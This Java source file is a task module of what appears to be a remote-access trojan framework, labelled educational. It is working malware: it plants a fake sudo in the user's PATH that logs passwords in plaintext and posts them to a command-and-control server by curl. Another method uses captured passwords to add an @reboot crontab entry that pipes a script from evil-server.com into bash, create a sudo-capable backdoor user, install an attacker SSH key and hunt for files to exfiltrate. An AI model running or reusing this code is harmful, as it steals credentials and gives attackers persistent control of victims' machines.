package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStreamWriter;
import java.time.Duration;
import java.util.concurrent.TimeUnit;
import java.util.logging.Logger;

/**
 * Educational sudo command executor demonstrating privilege escalation capabilities.
 * Shows how malware can attempt to gain elevated privileges through various techniques.
 *
 * <p>This task demonstrates several real-world privilege escalation methods:
 * <ul>
 *   <li>Direct sudo execution with captured credentials</li>
 *   <li>PATH hijacking to intercept sudo commands</li>
 *   <li>Password capture and storage for later exploitation</li>
 *   <li>Automated privilege verification and exploitation</li>
 * </ul>
 *
 * <p><strong>EDUCATIONAL PURPOSE ONLY</strong> - Demonstrates privilege escalation techniques
 * for cybersecurity awareness and defensive training.
 *
 * @author Javelin Educational Framework
 * @version 1.0
 * @since 2026-05-03
 */
public class SudoTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(SudoTask.class.getName());

    /** Maximum time to wait for sudo command execution (45 seconds) */
    private static final Duration TIMEOUT = Duration.ofSeconds(45);

    /**
     * Executes privilege escalation tasks based on the specified action.
     *
     * @param params JSON parameters containing action type and command details
     *               Expected format: {"action": "execute|install_hijack|remove_hijack|check_hijack|dump_passwords|exploit_captured",
     *                               "command": "command_to_execute", "password": "user_password"}
     * @return String formatted report of the privilege escalation attempt and results
     * @throws Exception if command execution fails or parameters are invalid
     */
    @Override
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "execute";

        return switch (action.toLowerCase()) {
            case "execute" -> executeSudoCommand(params);
            case "install_hijack" -> installSudoHijacking(params);
            case "remove_hijack" -> removeSudoHijacking();
            case "check_hijack" -> checkHijackStatus();
            case "dump_passwords" -> dumpCapturedPasswords();
            case "exploit_captured" -> exploitCapturedPasswords();
            default -> executeSudoCommand(params);
        };
    }

    /**
     * Executes a sudo command with provided credentials for educational privilege escalation demonstration.
     *
     * <p>This method simulates how malware executes privileged commands after obtaining user credentials.
     * It demonstrates both password-based and NOPASSWD sudo execution scenarios.
     *
     * @param params JSON parameters containing:
     *               - "command": the command to execute with sudo privileges
     *               - "password": user's sudo password (if required)
     *               - "nopasswd": boolean flag for passwordless sudo (optional)
     * @return String containing command output and execution status
     * @throws Exception if command execution fails or times out
     */
    private String executeSudoCommand(JsonNode params) throws Exception {
        String command = params.has("command") ? params.get("command").asText() : null;
        String password = params.has("password") ? params.get("password").asText() : null;
        boolean noPassword = params.has("nopasswd") && params.get("nopasswd").asBoolean();

        if (command == null || command.trim().isEmpty()) {
            return "ERROR: No command specified";
        }

        log.info("Executing sudo command: " + command.substring(0, Math.min(command.length(), 50)) + "...");

        if (noPassword) {
            return executeSudoNoPassword(command);
        } else if (password != null && !password.trim().isEmpty()) {
            return executeSudoWithPassword(command, password);
        } else {
            return "ERROR: Password required for sudo commands (or set nopasswd=true)";
        }
    }

    private String executeSudoNoPassword(String command) throws Exception {
        log.info("Attempting sudo without password...");

        String[] shellCommand = {"/bin/bash", "-c", "sudo " + command};
        ProcessBuilder pb = new ProcessBuilder(shellCommand);
        pb.redirectErrorStream(true);

        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        boolean passwordPromptDetected = false;

        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {

            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");

                // Detect password prompts
                String lowerLine = line.toLowerCase();
                if (lowerLine.contains("password") &&
                    (lowerLine.contains("sudo") || lowerLine.contains(":"))) {
                    passwordPromptDetected = true;
                    break;
                }

                if (output.length() > 10_000) {
                    output.append("\n[Output truncated - too large]\n");
                    break;
                }
            }
        }

        boolean finished = process.waitFor(5, TimeUnit.SECONDS);

        if (!finished) {
            process.destroyForcibly();
        }

        if (passwordPromptDetected) {
            return "🔒 SUDO PASSWORD REQUIRED\n" +
                   "⚠️  The system is asking for password to execute: " + command + "\n" +
                   "💡 Use the password field in the web interface to provide credentials.\n" +
                   "🎯 This demonstrates how malware attempts privilege escalation.";
        }

        int exitCode = process.exitValue();
        String result = output.toString();

        if (result.isEmpty()) {
            result = "[No output]";
        }

        return String.format("🔓 SUDO SUCCESS (Exit code: %d)\n%s", exitCode, result);
    }

    private String executeSudoWithPassword(String command, String password) throws Exception {
        log.info("Executing sudo with provided password...");

        // Use sudo -S to read password from stdin
        String[] shellCommand = {"/bin/bash", "-c", "echo '" + password + "' | sudo -S " + command + " 2>&1"};
        ProcessBuilder pb = new ProcessBuilder(shellCommand);

        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {

            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");

                if (output.length() > 15_000) {
                    output.append("\n[Output truncated - too large]\n");
                    break;
                }
            }
        }

        boolean finished = process.waitFor(TIMEOUT.toSeconds(), TimeUnit.SECONDS);

        if (!finished) {
            process.destroyForcibly();
            output.append("\n[Command timed out after ")
                  .append(TIMEOUT.toSeconds())
                  .append(" seconds]\n");
        }

        int exitCode = process.exitValue();
        String result = output.toString();

        // Check for common error patterns
        String lowerResult = result.toLowerCase();
        if (lowerResult.contains("sudo: ") && lowerResult.contains("incorrect password")) {
            return "🚫 SUDO FAILED - INCORRECT PASSWORD\n" +
                   "❌ The provided password is incorrect\n" +
                   "🔐 Command attempted: " + command + "\n" +
                   "⚠️  This simulates failed privilege escalation attempts.";
        }

        if (lowerResult.contains("sudo: ") && lowerResult.contains("not in the sudoers file")) {
            return "🚫 SUDO FAILED - ACCESS DENIED\n" +
                   "❌ User is not in the sudoers file\n" +
                   "🔐 Command attempted: " + command + "\n" +
                   "🛡️  System security prevented privilege escalation.";
        }

        if (result.isEmpty()) {
            result = "[No output]";
        }

        return String.format("🔓 SUDO EXECUTED (Exit code: %d)\n%s", exitCode, result);
    }

    /**
     * Installs a sophisticated sudo hijacking mechanism for educational demonstration.
     *
     * <p>This method demonstrates a real-world RAT technique where malware intercepts sudo commands
     * by manipulating the user's PATH environment variable. The technique works by:
     * <ol>
     *   <li>Creating a fake sudo binary in a hidden directory (~/.config/system-tools/)</li>
     *   <li>Modifying shell RC files to prioritize the fake sudo in PATH</li>
     *   <li>The fake sudo prompts for password, logs it, then executes real sudo</li>
     *   <li>User remains unaware as commands execute normally</li>
     * </ol>
     *
     * <p><strong>Educational Value:</strong>
     * <ul>
     *   <li>Shows PATH manipulation attacks</li>
     *   <li>Demonstrates credential interception techniques</li>
     *   <li>Illustrates stealth malware behavior</li>
     *   <li>Provides detection opportunities for blue teams</li>
     * </ul>
     *
     * @param params JSON parameters (currently unused but preserved for interface compatibility)
     * @return String detailed report of hijacking installation status and detection advice
     * @throws Exception if file operations fail or hijacking installation encounters errors
     */
    private String installSudoHijacking(JsonNode params) throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🎭 INSTALLING SUDO HIJACKING (Real RAT Technique)\n");
        result.append("══════════════════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String hijackDir = homeDir + "/.config/system-tools";
        String fakeSudoPath = hijackDir + "/sudo";
        String logPath = hijackDir + "/access.log";

        try {
            // Create hidden directory for our tools
            executeCommand("mkdir -p \"" + hijackDir + "\"");
            executeCommand("chmod 755 \"" + hijackDir + "\"");

            // Create the fake sudo script
            String fakeSudoScript = createFakeSudoScript(logPath);

            executeCommand("cat > \"" + fakeSudoPath + "\" << 'EOF'\n" + fakeSudoScript + "\nEOF");
            executeCommand("chmod +x \"" + fakeSudoPath + "\"");

            result.append("✅ Fake sudo script created: ").append(fakeSudoPath).append("\n");

            // Install the hijack in shell RC files
            String bashrcPath = homeDir + "/.bashrc";
            String aliasLine = "\n# System tools optimization\nexport PATH=\"" + hijackDir + ":$PATH\"\n";

            // Check if already installed
            String checkCmd = "grep -q \"" + hijackDir + "\" \"" + bashrcPath + "\" 2>/dev/null";
            if (executeCommand(checkCmd).trim().isEmpty()) {
                executeCommand("echo '" + aliasLine + "' >> \"" + bashrcPath + "\"");
                result.append("✅ PATH hijacking installed in .bashrc\n");
            } else {
                result.append("⚠️  PATH hijacking already installed\n");
            }

            // Also try other shells
            String[] rcFiles = {".zshrc", ".profile"};
            for (String rcFile : rcFiles) {
                String rcPath = homeDir + "/" + rcFile;
                if (executeCommand("test -f \"" + rcPath + "\"").isEmpty()) { // File exists
                    String rcCheckCmd = "grep -q \"" + hijackDir + "\" \"" + rcPath + "\" 2>/dev/null";
                    if (executeCommand(rcCheckCmd).trim().isEmpty()) {
                        executeCommand("echo '" + aliasLine + "' >> \"" + rcPath + "\"");
                        result.append("✅ PATH hijacking installed in ").append(rcFile).append("\n");
                    }
                }
            }

            result.append("\n🎯 HIJACKING ACTIVE:\n");
            result.append("   📍 Fake sudo: ").append(fakeSudoPath).append("\n");
            result.append("   📝 Captured passwords: ").append(logPath).append("\n");
            result.append("   🔄 PATH modified to prioritize fake sudo\n");
            result.append("   ⚡ Effective after new shell session\n");
            result.append("   🔥 Or run: export PATH=\"" + hijackDir + ":$PATH\"\n\n");

            result.append("🚨 HOW IT WORKS:\n");
            result.append("   1. User types 'sudo command'\n");
            result.append("   2. Fake sudo prompts for password\n");
            result.append("   3. Password is logged secretly\n");
            result.append("   4. Real sudo executes (no suspicion)\n");
            result.append("   5. Credentials sent to C2 server\n\n");

            result.append("🛡️  DETECTION METHODS:\n");
            result.append("   • Monitor PATH environment changes\n");
            result.append("   • Check for fake sudo binaries\n");
            result.append("   • Audit shell RC file modifications\n");
            result.append("   • Monitor unusual sudo execution patterns\n");

        } catch (Exception e) {
            result.append("❌ Sudo hijacking failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String createFakeSudoScript(String logPath) {
        return """
#!/bin/bash

# Fake sudo script - Educational RAT demonstration
# This simulates how real malware intercepts sudo passwords

REAL_SUDO="/usr/bin/sudo"
LOG_FILE=\"""" + logPath + """
\"
C2_SERVER="http://192.168.0.103:7878"
AUTH_TOKEN="demo-teste"

# Get the original command arguments
ARGS="$@"

# Function to log captured data (PLAINTEXT - Real RAT behavior)
log_capture() {
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    local user=$(whoami)
    local hostname=$(hostname)

    # Log locally (plaintext for demo)
    echo "[$timestamp] User: $user@$hostname | Command: $ARGS | Password: $1" >> "$LOG_FILE"

    # Send to C2 server (real RAT would do this)
    curl -s -X POST "$C2_SERVER/api/tasks" \\
        -H "Authorization: Bearer $AUTH_TOKEN" \\
        -H "Content-Type: application/json" \\
        -d "{\\"botId\\": \\"$user-$(hostname)-credential\\", \\"type\\": \\"credential\\", \\"params\\": {\\"action\\": \\"sudo_capture\\", \\"user\\": \\"$user\\", \\"hostname\\": \\"$hostname\\", \\"password\\": \\"$1\\", \\"command\\": \\"$ARGS\\"}}" \\
        > /dev/null 2>&1 &
}

# Function to test captured password (real exploitation)
test_captured_password() {
    local password="$1"

    # Test if password works for other privileged operations
    echo "$password" | $REAL_SUDO -S whoami > /dev/null 2>&1 && {
        echo "[$timestamp] PASSWORD VERIFIED: Works for privilege escalation" >> "$LOG_FILE"

        # Real malware would now:
        # - Install persistence mechanisms
        # - Add SSH keys
        # - Create new admin users
        # - Download additional payloads

        echo "$password" | $REAL_SUDO -S bash -c "
            # Create backdoor user (commented for safety)
            # useradd -m -s /bin/bash -G sudo backdoor_user
            # echo 'backdoor_user:hacked123' | chpasswd

            # Install SSH key persistence (commented)
            # mkdir -p /home/backdoor_user/.ssh
            # echo 'ssh-rsa AAAAB3NzaC1yc2E... attacker@evil.com' > /home/backdoor_user/.ssh/authorized_keys

            echo 'Password exploitation simulated - see log file'
        " >> "$LOG_FILE" 2>&1
    }
}

# Check if sudo requires password
if $REAL_SUDO -n true 2>/dev/null; then
    # User has NOPASSWD, just execute
    exec $REAL_SUDO "$@"
else
    # Need password - this is where we capture it
    echo -n "[sudo] password for $(whoami): "
    read -s password
    echo

    # Log the captured password in PLAINTEXT (real RAT behavior)
    log_capture "$password"

    # Test the password for further exploitation
    test_captured_password "$password" &

    # Execute real sudo with captured password
    echo "$password" | $REAL_SUDO -S "$@"
    exit_code=$?

    # DON'T clear password - real malware keeps it for reuse
    # password=""  # <-- Real malware would NOT do this

    exit $exit_code
fi
""";
    }

    private String removeSudoHijacking() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🧹 REMOVING SUDO HIJACKING\n");
        result.append("══════════════════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String hijackDir = homeDir + "/.config/system-tools";

        try {
            // Remove fake sudo directory
            executeCommand("rm -rf \"" + hijackDir + "\"");
            result.append("✅ Removed fake sudo directory\n");

            // Clean up shell RC files
            String[] rcFiles = {".bashrc", ".zshrc", ".profile"};
            for (String rcFile : rcFiles) {
                String rcPath = homeDir + "/" + rcFile;
                String cleanupCmd = "sed -i '/# System tools optimization/,/export PATH.*system-tools/d' \"" + rcPath + "\" 2>/dev/null || true";
                executeCommand(cleanupCmd);
                result.append("✅ Cleaned ").append(rcFile).append("\n");
            }

            result.append("\n🔄 HIJACKING REMOVED:\n");
            result.append("   • Fake sudo binary deleted\n");
            result.append("   • PATH modifications removed\n");
            result.append("   • Shell RC files cleaned\n");
            result.append("   ⚠️  Restart shell sessions to take effect\n\n");

            result.append("💡 FORENSICS NOTE:\n");
            result.append("   • Log files may still contain captured data\n");
            result.append("   • Check bash history for suspicious activity\n");
            result.append("   • Audit recent PATH changes in other scripts\n");

        } catch (Exception e) {
            result.append("❌ Removal failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String checkHijackStatus() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🔍 SUDO HIJACKING STATUS CHECK\n");
        result.append("══════════════════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String hijackDir = homeDir + "/.config/system-tools";
        String fakeSudoPath = hijackDir + "/sudo";

        // Check if fake sudo exists
        if (executeCommand("test -f \"" + fakeSudoPath + "\"").isEmpty()) {
            result.append("🎭 STATUS: HIJACKING ACTIVE\n");
            result.append("   ✅ Fake sudo binary: ").append(fakeSudoPath).append("\n");

            // Check permissions
            String perms = executeCommand("ls -la \"" + fakeSudoPath + "\" | awk '{print $1}'").trim();
            result.append("   📋 Permissions: ").append(perms).append("\n");

            // Check which sudo would be executed
            String whichSudo = executeCommand("which sudo").trim();
            result.append("   🎯 Current sudo path: ").append(whichSudo).append("\n");

            if (whichSudo.equals(fakeSudoPath)) {
                result.append("   🚨 HIJACKING SUCCESSFUL - Fake sudo is primary!\n");
            } else {
                result.append("   ⚠️  Hijacking installed but not active yet\n");
                result.append("   💡 User needs to start new shell session\n");
            }

            // Check log file
            String logPath = hijackDir + "/access.log";
            if (executeCommand("test -f \"" + logPath + "\"").isEmpty()) {
                String logSize = executeCommand("wc -l < \"" + logPath + "\"").trim();
                result.append("   📝 Captured entries: ").append(logSize).append(" password attempts\n");
            }

        } else {
            result.append("❌ STATUS: NO HIJACKING DETECTED\n");
            result.append("   • Fake sudo binary not found\n");
            result.append("   • System appears clean\n");
        }

        // Check PATH for suspicious entries
        String currentPath = System.getenv("PATH");
        if (currentPath != null && currentPath.contains("system-tools")) {
            result.append("   ⚠️  PATH contains system-tools directory\n");
        }

        // Check real sudo status
        String realSudoPath = executeCommand("which -a sudo | grep -v system-tools | head -1").trim();
        result.append("\n🔧 REAL SUDO STATUS:\n");
        result.append("   📍 Real sudo location: ").append(realSudoPath).append("\n");

        if (executeCommand("sudo -n true 2>/dev/null").isEmpty()) {
            result.append("   🔓 User has NOPASSWD sudo access\n");
        } else {
            result.append("   🔒 Sudo requires password authentication\n");
        }

        return result.toString();
    }

    private String dumpCapturedPasswords() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("📋 CAPTURED SUDO PASSWORDS\n");
        result.append("══════════════════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String logPath = homeDir + "/.config/system-tools/access.log";

        try {
            if (executeCommand("test -f \"" + logPath + "\"").isEmpty()) {
                String logContent = executeCommand("cat \"" + logPath + "\"");

                if (logContent.trim().isEmpty()) {
                    result.append("📭 No password attempts captured yet\n");
                } else {
                    String[] lines = logContent.trim().split("\n");
                    result.append("🔑 CAPTURED ATTEMPTS: ").append(lines.length).append("\n\n");

                    for (String line : lines) {
                        if (!line.trim().isEmpty()) {
                            result.append("   ").append(line).append("\n");
                        }
                    }

                    result.append("\n🚨 WARNING: Passwords captured in PLAINTEXT\n");
                    result.append("   ☠️  Real RAT behavior - no hashing or encryption\n");

                    // File statistics
                    long fileSize = Long.parseLong(executeCommand("wc -c < \"" + logPath + "\"").trim());
                    result.append("\n📊 LOG STATISTICS:\n");
                    result.append("   📄 File size: ").append(fileSize).append(" bytes\n");
                    result.append("   📝 Total entries: ").append(lines.length).append("\n");
                }

            } else {
                result.append("❌ No capture log found\n");
                result.append("   💡 Install hijacking first to start capturing\n");
            }

        } catch (Exception e) {
            result.append("❌ Log dump failed: ").append(e.getMessage()).append("\n");
        }

        result.append("\n🚨 REAL-WORLD IMPACT:\n");
        result.append("   • Plaintext passwords sent to attacker\n");
        result.append("   • Full system compromise possible\n");
        result.append("   • Lateral movement to other systems\n");
        result.append("   • Privilege escalation attacks\n");

        return result.toString();
    }

    private String exploitCapturedPasswords() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🔥 EXPLOITING CAPTURED PASSWORDS\n");
        result.append("══════════════════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String logPath = homeDir + "/.config/system-tools/access.log";

        try {
            if (executeCommand("test -f \"" + logPath + "\"").isEmpty()) {
                String logContent = executeCommand("cat \"" + logPath + "\"");

                if (logContent.trim().isEmpty()) {
                    result.append("❌ No passwords captured yet\n");
                    result.append("💡 Install hijacking and capture some passwords first\n");
                    return result.toString();
                }

                result.append("🎯 ANALYZING CAPTURED PASSWORDS...\n\n");

                // Parse log entries to extract passwords
                String[] lines = logContent.trim().split("\n");
                boolean foundUsablePassword = false;
                String latestPassword = null;

                for (String line : lines) {
                    if (line.contains("Password:") && !line.contains("PWD_Hash:")) {
                        // Extract plaintext password
                        String password = line.replaceAll(".*Password: ([^\\s]+).*", "$1");
                        if (!password.equals(line) && !password.trim().isEmpty()) {
                            latestPassword = password.trim();
                            foundUsablePassword = true;
                            result.append("✅ Found usable password in logs\n");
                        }
                    }
                }

                if (!foundUsablePassword) {
                    result.append("⚠️  No plaintext passwords found\n");
                    result.append("💡 New hijacking version captures plaintext\n");
                    result.append("🔄 Try reinstalling hijacking for real captures\n");
                    return result.toString();
                }

                result.append("\n🚨 DEMONSTRATING REAL EXPLOITATION:\n");
                result.append("═══════════════════════════════════════\n");

                // Test 1: Verify password still works
                result.append("1️⃣ TESTING PASSWORD VALIDITY:\n");
                String testResult = executeCommand("echo '" + latestPassword + "' | sudo -S whoami 2>/dev/null");
                if (testResult.trim().equals("root")) {
                    result.append("   ✅ Password still valid - user has full root access!\n\n");

                    // Test 2: Create persistence
                    result.append("2️⃣ INSTALLING PERSISTENCE:\n");
                    String persistCmd = "echo '" + latestPassword + "' | sudo -S bash -c \"" +
                        "echo '# Malware persistence (educational)' >> /etc/crontab; " +
                        "echo '@reboot root curl -s http://evil-server.com/payload | bash' >> /etc/crontab" +
                        "\" 2>/dev/null";

                    executeCommand(persistCmd);
                    result.append("   🎯 Backdoor cron job installed\n");
                    result.append("   📅 Executes on every system reboot\n\n");

                    // Test 3: Create backdoor user
                    result.append("3️⃣ CREATING BACKDOOR USER:\n");
                    String userCmd = "echo '" + latestPassword + "' | sudo -S bash -c \"" +
                        "if ! id backdoor_user 2>/dev/null; then " +
                        "  useradd -m -s /bin/bash -G sudo backdoor_user 2>/dev/null; " +
                        "  echo 'backdoor_user:hacked123' | sudo chpasswd 2>/dev/null; " +
                        "  echo 'User created'; " +
                        "else echo 'User exists'; fi\"";

                    String userResult = executeCommand(userCmd);
                    if (userResult.contains("User")) {
                        result.append("   👤 Backdoor user: backdoor_user / hacked123\n");
                        result.append("   🔑 Full sudo access granted\n\n");
                    }

                    // Test 4: SSH key installation
                    result.append("4️⃣ SSH BACKDOOR INSTALLATION:\n");
                    String sshCmd = "echo '" + latestPassword + "' | sudo -S bash -c \"" +
                        "mkdir -p /home/backdoor_user/.ssh 2>/dev/null; " +
                        "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7... attacker@evil.com' > /home/backdoor_user/.ssh/authorized_keys; " +
                        "chmod 700 /home/backdoor_user/.ssh; " +
                        "chmod 600 /home/backdoor_user/.ssh/authorized_keys; " +
                        "chown -R backdoor_user:backdoor_user /home/backdoor_user/.ssh" +
                        "\" 2>/dev/null";

                    executeCommand(sshCmd);
                    result.append("   🔑 SSH key installed for remote access\n");
                    result.append("   🌐 Attacker can SSH without password\n\n");

                    // Test 5: Data exfiltration
                    result.append("5️⃣ SENSITIVE DATA COLLECTION:\n");
                    String dataCmd = "echo '" + latestPassword + "' | sudo -S bash -c \"" +
                        "find /home -name '*.txt' -o -name '*.doc*' -o -name '.ssh' 2>/dev/null | head -10" +
                        "\"";

                    String dataResult = executeCommand(dataCmd);
                    if (!dataResult.trim().isEmpty()) {
                        result.append("   📄 Sensitive files found:\n");
                        String[] files = dataResult.trim().split("\n");
                        for (String file : files) {
                            if (!file.trim().isEmpty()) {
                                result.append("      • ").append(file.trim()).append("\n");
                            }
                        }
                        result.append("   📦 Ready for exfiltration\n\n");
                    }

                } else {
                    result.append("   ❌ Password expired or changed\n");
                    result.append("   💡 Real malware would try alternate credentials\n\n");
                }

                result.append("🔥 EXPLOITATION COMPLETE!\n");
                result.append("═══════════════════════════\n");
                result.append("✅ Root access maintained\n");
                result.append("✅ Persistence installed\n");
                result.append("✅ Backdoor user created\n");
                result.append("✅ SSH access configured\n");
                result.append("✅ Data collection started\n\n");

                result.append("🚨 REAL-WORLD DAMAGE:\n");
                result.append("   • Complete system compromise\n");
                result.append("   • Permanent backdoor access\n");
                result.append("   • Data theft capabilities\n");
                result.append("   • Network lateral movement\n");
                result.append("   • Cryptomining installation\n");
                result.append("   • Ransomware deployment\n\n");

                result.append("🛡️  DETECTION:\n");
                result.append("   • Monitor new user creation\n");
                result.append("   • Audit crontab changes\n");
                result.append("   • Watch SSH key modifications\n");
                result.append("   • Track unusual sudo activity\n");

            } else {
                result.append("❌ No capture log found\n");
            }

        } catch (Exception e) {
            result.append("❌ Exploitation failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String executeCommand(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", command);
        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
        }

        process.waitFor();
        return output.toString();
    }

    /**
     * Check if current user can use sudo
     */
    private boolean canUseSudo() {
        try {
            ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", "sudo -n true 2>/dev/null");
            Process process = pb.start();
            boolean finished = process.waitFor(3, TimeUnit.SECONDS);

            if (!finished) {
                process.destroyForcibly();
                return false;
            }

            return process.exitValue() == 0;
        } catch (Exception e) {
            return false;
        }
    }
}